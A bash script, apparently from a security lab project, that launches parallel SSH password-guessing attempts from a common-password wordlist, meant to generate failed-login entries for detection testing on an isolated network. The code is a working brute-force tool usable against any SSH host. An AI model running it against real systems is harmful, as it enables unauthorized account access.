#!/usr/bin/env bash
# Predefined SSH credential-guessing burst (runs inside the attacker container).
#
# Guesses passwords from a common-password wordlist, cycling through it until
# `attempts` tries are made, so a big burst stays realistic instead of using
# throwaway strings. Attempts run concurrently (capped) so a large burst stays
# fast even though sshd delays each failure. Every attempt is wrong, so all fail
# and show up in the target's auth.log. Lab use only, on the isolated network.
#
#   ssh_bruteforce.sh <host> <port> <user> [attempts] [wordlist] [parallel]
set -u
host="${1:?host}"
port="${2:?port}"
user="${3:?user}"
attempts="${4:-120}"
# Resolve relative to this script so it works both in the container
# (/opt/wordlists) and from the repo during tests.
here="$(cd "$(dirname "$0")" && pwd)"
wordlist="${5:-$here/../wordlists/passwords.txt}"
parallel="${6:-12}"

mapfile -t passwords < <(grep -v '^[[:space:]]*$' "$wordlist")
count="${#passwords[@]}"
if [ "$count" -eq 0 ]; then
  echo "ssh_bruteforce: empty wordlist '$wordlist'" >&2
  exit 2
fi

try_login() {
  sshpass -p "$1" ssh \
    -o StrictHostKeyChecking=no \
    -o ConnectTimeout=3 \
    -o PreferredAuthentications=password \
    -o PubkeyAuthentication=no \
    -p "$port" "${user}@${host}" true 2>/dev/null || true
}

for i in $(seq 1 "$attempts"); do
  try_login "${passwords[$(( (i - 1) % count ))]}" &
  while [ "$(jobs -r -p | wc -l)" -ge "$parallel" ]; do wait -n; done
done
wait
echo "done: ${attempts} failed login attempts against ${host}:${port}"
